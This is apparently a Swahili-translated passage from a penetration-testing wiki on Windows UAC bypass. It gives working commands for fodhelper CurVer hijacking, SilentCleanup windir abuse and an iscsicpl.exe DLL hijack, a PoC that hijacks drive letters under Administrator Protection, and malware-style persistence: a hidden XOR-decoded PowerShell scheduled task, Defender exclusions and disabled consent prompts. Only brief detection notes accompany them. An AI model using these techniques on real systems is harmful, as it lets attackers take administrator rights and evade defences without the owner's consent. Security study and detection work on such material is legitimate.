Sampuli za hivi majuzi zinazotumia vibaya `fodhelper.exe` huepuka `DelegateExecute` na badala yake **huelekeza upya ProgID ya `ms-settings`** kupitia thamani ya `CurVer` ya kila mtumiaji. Binari inayojiinua kiotomatiki bado hutafuta kidhibiti chini ya `HKCU`, kwa hiyo tokeni ya msimamizi haihitajiki ili kuweka funguo:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Baada ya kupata uadilifu wa juu, programu hasidi kwa kawaida **huzima vidokezo vya baadaye** kwa kuweka `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` kuwa `0`, kisha hufanya hatua nyingine za kukwepa ulinzi (kwa mfano, `Add-MpPreference -ExclusionPath C:\ProgramData`) na kuunda upya uendelevu ili kuendesha kwa uadilifu wa juu. Kazi ya kawaida ya kudumu huhifadhi **skripti ya PowerShell iliyosimbwa kwa XOR** kwenye diski na kuifungua/kuiendesha kwenye kumbukumbu kila saa:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Aina hii bado husafisha programu ya kushusha faili na kuacha mizigo iliyowekwa tu, hivyo utambuzi hutegemea kufuatilia **utekaji wa `CurVer`**, kuchezea `ConsentPromptBehaviorAdmin`, kuunda vighairi vya Defender, au kazi zilizopangwa zinazofungua kwa usimbuaji PowerShell kwenye kumbukumbu.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Kukwepa UAC kupitia kazi ya `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` huzindua `cleanmgr.exe` kwa ruhusa za juu zaidi na kupanua `%windir%` kutoka kwenye mazingira ya mtumiaji. Ukidhibiti `HKCU\Environment\windir`, unaweza kuelekeza upanuzi huo kwenye amri yoyote na kupata uadilifu wa juu bila kisanduku cha idhini.<sup>[[8]](#references)</sup> Njia hii bado inafaa kujaribiwa kwenye matoleo ya hivi karibuni kwa kuwa UACME bado inaorodhesha mbinu hii kuwa hai, na ufuatiliaji wa hivi majuzi wa masuala unaonyesha kuwa Windows 11 24H2 huenda ikahitaji marekebisho madogo tu ya nukuu.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Ikiwa kazi itaweka njia ndani ya nukuu kwenye build hiyo, jaribu tena huku programu ya kutekeleza ikiishia na nukuu (kwa mfano `cmd.exe"`). Safisha `HKCU\Environment\windir` kila mara baada ya majaribio.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Njia nyingine za kukwepa UAC

Njia nyingi za zamani za kukwepa UAC zinazotumia mtiririko wa UI, vitu vya COM, au mwingiliano wa eneo-kazi zinahitaji **kipindi kamili cha mwingiliano** na mwathiriwa; ganda la kawaida la `nc.exe` au huduma inayoendeshwa katika **Session 0** mara nyingi haitoshi.

Mara nyingi unaweza kutatua hili kwa kutumia kipindi cha **meterpreter** . Hamia kwenye **mchakato** ambao thamani yake ya **Session** ni **1**:

![Elekeza ms-settings kwenye kiendelezi maalum (.thm) na uhusishe kiendelezi hicho na programu yetu ya kutekeleza - Njia nyingine za kukwepa UAC: Unaweza kufanya hivi kwa kutumia kipindi cha meterpreter. Hamia kwenye mchakato ambao Session yake...](<../../images/image (863).png>)

(_explorer.exe_ inapaswa kufanya kazi)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Kukwepa UAC kwa kutumia GUI

Ikiwa una ufikiaji wa **GUI, unaweza kukubali tu kidokezo cha UAC** kinapoonekana; huhitaji kabisa mbinu ya kiufundi ya kukwepa UAC. Kwa hiyo, kupata kipindi cha GUI mara nyingi kunatosha kushinda usumbufu wa kiutendaji unaosababishwa na UAC.

Zaidi ya hayo, ukipata kipindi cha GUI ambacho mtu alikuwa akikitumia (huenda kupitia RDP), kuna **baadhi ya zana zitakazokuwa zinaendeshwa kama msimamizi** ambazo unaweza **kuendesha** **cmd** , kwa mfano, **kama msimamizi** moja kwa moja bila kuulizwa tena na UAC, kama ilivyo kwa [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Huenda hii ikawa **ya siri zaidi**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Kukwepa UAC kwa brute-force yenye kelele

Ikiwa kelele inakubalika, zana kama [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) inaweza kuomba ruhusa za juu mara kwa mara hadi mtumiaji akubali.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Mbinu yako mwenyewe ya kukwepa UAC - Mbinu ya msingi

Ukiangalia **UACME** , utaona kwamba **mbinu nyingi za kukwepa UAC hutumia vibaya utekaji wa DLL** (mara nyingi kwa kufanya programu-jalizi iliyoinuliwa ipakie DLL inayodhibitiwa na mshambuliaji kutoka kwenye njia inayoweza kuandikika). [Soma hili ili ujifunze jinsi ya kupata udhaifu wa utekaji wa DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Tafuta programu-jalizi inayoweza **kujiinua kiotomatiki** (hakikisha kwamba ikiendeshwa, hufanya kazi katika kiwango cha uadilifu wa juu).
2. Ukitumia procmon, tafuta matukio ya "**NAME NOT FOUND**" ambayo yanaweza kuathiriwa na **utekaji wa DLL**.
3. Huenda utahitaji **kuandika** DLL ndani ya baadhi ya **njia zilizolindwa** (kama vile C:\Windows\System32) ambako huna ruhusa za kuandika. Unaweza kukwepa hili kwa kutumia:
   1. **wusa.exe**: Windows 7, 8 na 8.1. Hukuwezesha kutoa yaliyomo kwenye faili ya CAB ndani ya njia zilizolindwa (kwa sababu zana hii huendeshwa katika kiwango cha uadilifu wa juu).
   2. **IFileOperation**: Windows 10.
4. Andaa **skripti** ya kunakili DLL yako ndani ya njia iliyolindwa na kuendesha programu-jalizi iliyo hatarini na inayojinua kiotomatiki.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Mbinu nyingine ya kukwepa UAC

Inahusisha kufuatilia iwapo **programu-jalizi inayojinua kiotomatiki** inajaribu **kusoma** kutoka kwenye **rejista** **jina/njia** ya **programu-jalizi** au **amri** ya **kuendeshwa** (hili linavutia zaidi ikiwa programu-jalizi hutafuta taarifa hii ndani ya **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Kukwepa UAC kupitia utekaji wa DLL wa `SysWOW64\iscsicpl.exe` + `PATH` ya mtumiaji

`C:\Windows\SysWOW64\iscsicpl.exe` ya biti 32 ni programu-jalizi **inayojinua kiotomatiki** inayoweza kutumiwa vibaya kupakia `iscsiexe.dll` kwa kufuata mpangilio wa utafutaji. Ikiwa unaweza kuweka `iscsiexe.dll` hasidi ndani ya folda **inayoweza kuandikwa na mtumiaji** , kisha urekebishe `PATH` ya mtumiaji wa sasa (kwa mfano kupitia `HKCU\Environment\Path`) ili folda hiyo itafutwe, Windows inaweza kupakia DLL ya mshambuliaji ndani ya mchakato wa `iscsicpl.exe` ulioinuliwa **bila kuonyesha kidokezo cha UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Maelezo ya kiutendaji:
- Hii ni muhimu mtumiaji wa sasa akiwa kwenye **Administrators** lakini anaendesha katika **Uadilifu wa Kati** kwa sababu ya UAC.
- Nakala ya **SysWOW64** ndiyo inayohusika na mbinu hii ya kukwepa. Ichukulie nakala ya **System32** kama faili tofauti inayoweza kutekelezwa, na uthibitishe tabia yake kivyake.
- Mbinu hii inachanganya **kujiinua kiotomatiki** na **kuteka nyara mpangilio wa utafutaji wa DLL**, kwa hivyo mtiririko uleule wa ProcMon unaotumiwa kwa mbinu nyingine za kukwepa UAC unaweza kusaidia kuthibitisha upakiaji wa DLL inayokosekana.

Mtiririko wa chini kabisa:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Mawazo ya kugundua:
- Toa tahadhari kuhusu `reg add` / uandishi kwenye sajili kwa `HKCU\Environment\Path` unaofuatwa mara moja na utekelezaji wa `C:\Windows\SysWOW64\iscsicpl.exe`.
- Tafuta `iscsiexe.dll` katika maeneo **yanayodhibitiwa na mtumiaji** kama vile `%TEMP%` au `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Linganisha uzinduzi wa `iscsicpl.exe` na michakato tanzu isiyotarajiwa au upakiaji wa DLL kutoka nje ya saraka za kawaida za Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Utafiti mpya unaofaa kuchunguzwa kando

Baadhi ya minyororo ya mashambulizi ya baada ya 2024 haifanani tena na utekaji nyara wa kawaida wa sajili ya `HKCU\Software\Classes`. Kwa mfano, uchafuzi wa akiba ya muktadha wa uanzishaji unaweza kuunganisha **kubadilisha ramani ya hifadhi** na **uelekezaji upya wa DLL** ili kutoka kiwango cha uadilifu cha kati hadi cha juu kupitia UI zinazoaminika / faili zinazotekelezeka zinazojipa ruhusa za juu kiotomatiki kama vile `ctfmon.exe` na walengwa wa baadaye kama `fodhelper.exe`. Badala ya kurudia PoC kubwa hapa, angalia mifano fupi ya mzigo katika:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Ulinzi wa Msimamizi (hakikisho) wa utekaji nyara wa herufi ya hifadhi kupitia ramani ya kifaa cha DOS kwa kila kipindi cha kuingia

> [!NOTE]
> Kufikia Agosti 2026, Microsoft bado inaeleza Ulinzi wa Msimamizi kama **hakikisho la Insider**: utoaji wa Oktoba 2025 ulirudishwa nyuma na umepangwa kufanyika baadaye. Thibitisha kuwa **Hali ya Idhini ya Msimamizi yenye ulinzi wa Msimamizi** imewashwa kweli na kwamba kifaa kimewashwa upya kabla ya kujaribu minyororo hii; nambari ya toleo la kawaida la 25H2 pekee haithibitishi kuwa kipengele hiki kinatumika.<sup>[[10]](#references)</sup>

Kwa maelezo kamili ya sehemu za mashambulizi za `RAiLaunchAdminProcess` / UIAccess kwenye matoleo ya hakikisho ya Windows 11 25H2, angalia ukurasa maalum:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

“Ulinzi wa Msimamizi” wa Windows 11 25H2 hutumia tokeni za msimamizi kivuli zenye ramani za `\Sessions\0\DosDevices/<LUID>` kwa kila kipindi. Saraka huundwa tu inapohitajika na `SeGetTokenDeviceMap` wakati wa utatuzi wa kwanza wa `\??`. Mshambulizi akijifanya kuwa tokeni ya msimamizi kivuli katika **SecurityIdentification** pekee, saraka huundwa huku mshambuliaji akiwa **mmiliki** (hurithi `CREATOR OWNER`), hivyo kuwezesha viungo vya herufi za hifadhi vinavyotangulia `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Hatua:**

1. Kutoka kwenye kipindi chenye ruhusa za chini, ita `RAiProcessRunOnce` ili kuanzisha `runonce.exe` ya msimamizi kivuli bila kidokezo.
2. Nakili tokeni yake ya msingi na kuifanya tokeni ya **utambulisho** , kisha ijifanye kuwa tokeni hiyo unapofungua `\??` ili kulazimisha uundaji wa `\Sessions\0\DosDevices/<LUID>` chini ya umiliki wa mshambuliaji.
3. Unda kiungo cha mfano cha `C:` hapo kinachoelekeza kwenye hifadhi inayodhibitiwa na mshambuliaji; ufikiaji wa baadaye wa mfumo wa faili katika kipindi hicho hutatua `C:` kuwa njia ya mshambuliaji, na hivyo kuruhusu utekaji nyara wa DLL/faili bila kidokezo.

**PoC ya PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Kwenye mashine za hakikisho, Ulinzi wa Msimamizi hurekodi uidhinishaji na hitilafu kama matukio ya ETW **15031** na **15032** chini ya mtoa huduma wa `Microsoft-Windows-LUA`. Matukio hayo yanajumuisha SID ya mwombaji, njia ya programu, matokeo, akaunti ya msimamizi inayodhibitiwa na mbinu ya uthibitishaji, kwa hivyo majaribio ya mara kwa mara ya kutumia udhaifu au kushindwa kuendesha UI hayaachi telemetry bila rekodi.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Ingizo la eneo-kazi salama linalopitishwa kupitia mzunguko wa kumbukumbu ya pamoja unaoweza kuandikwa

Kisaidizi cha eneo-kazi salama kinaweza kudhoofisha kidokezo cha UAC ikiwa mtumiaji mwenye uadilifu wa kati anaweza kuandika kwenye IPC yake ya ingizo. Katika muundo wa Steam ulioripotiwa, `IClientSecureDesktop::BStartStreaming` huanzisha `secure_desktop_capture.exe` kama SYSTEM kwenye `winsta0\winlogon`. Hufichua `Global\SecureDesktopInput_mem-IPCWrapper` yenye ufikiaji `GENERIC_ALL` kwa watumiaji; kisaidizi hutumia maingizo ya mzunguko na kuita `SendInput` kwenye eneo-kazi salama. Hii ni tofauti na UIAccess au kubadilisha `PromptOnSecureDesktop`: ingizo hupitishwa na mchakato ambao tayari unaendeshwa humo. Tazama [uanzishaji wa IPC ya huduma](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) ili kuona jinsi mteja anavyofikia kidhibiti hiki. <sup>[[15]](#references)[[16]](#references)</sup>

Mzunguko una nafasi 128 zenye ukubwa wa baiti 173 kila moja. Kaunta za kuandika na kusoma ziko kwenye `0x414` na `0x418`, na nafasi `N` iko kwenye `0x41c + 173*N`. Weka baiti ya kwanza ya nafasi kuwa `0` kwa maandishi ya kawaida, nakili `INPUT` ya Windows yenye ukubwa wa baiti 40 mara tu baada yake, kisha ongeza kaunta ya kuandika. Kwa msimamizi mwenye uadilifu wa kati anayekabiliwa na kidokezo cha idhini, kubonyeza chini/kutoa kitufe cha `Y` kwenye kibodi kunaweza kuwezesha kidhibiti cha UAC cha kukubali baada ya kuzindua programu inayohitaji ruhusa za juu; hakuwezi kujibu kidokezo cha vitambulisho cha mtumiaji wa kawaida. **Kizuizi cha idhini bado ni muhimu**: kisaidizi hupitisha ingizo tu baada ya mtumiaji kuidhinisha kidokezo chake cha `InputEnabled` kwa kipindi cha sasa cha idhini cha siku 90. Ramani inayosomeka/kuandikika peke yake haithibitishi kwamba ingizo linafika kwenye kidokezo; linganisha kaunta ya kusoma kabla na baada ya jaribio linalodhibitiwa. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Jinsi Udhibiti wa Akaunti za Mtumiaji unavyofanya kazi](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Mkusanyiko wa mbinu za kukwepa UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Kichanganuzi cha uoanifu na kizindua cha kukwepa UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI Inatumia AI Kuzalisha Milango ya Nyuma ya PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operesheni TrueChaos: Kutumia Udhaifu wa Siku Sifuri dhidi ya Malengo ya Serikali za Kusini-Mashariki mwa Asia](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Kukwepa Ulinzi wa Wasimamizi wa Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Kukwepa UAC kwa Kutumia Kazi ya SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Mbinu za kukwepa UnifiedConsent, TabTip na Narrator Always Notify](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Ulinzi wa msimamizi](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Kuita Seva za RPC za Windows za Ndani kutoka .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte Yaiboresha CoolClient kwa Rootkit ya Kernel ya Windows Iliyotiwa Saini](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: Trojan ya Windows Isiyotambulika Kabisa Iliyoundwa Kupeleleza, Kuiba na Kutisha](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Kufungua Valvu](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Mifano ya Uthibitisho wa Dhana ya Kufungua Valvu](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC ya awali ya QuickAssist UAC Bypass](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Sera ya BrowserExecutableFolder ya Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Kukwepa Ulinzi wa Msimamizi kwa Kutumia Vibaya Ufikiaji wa UI](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
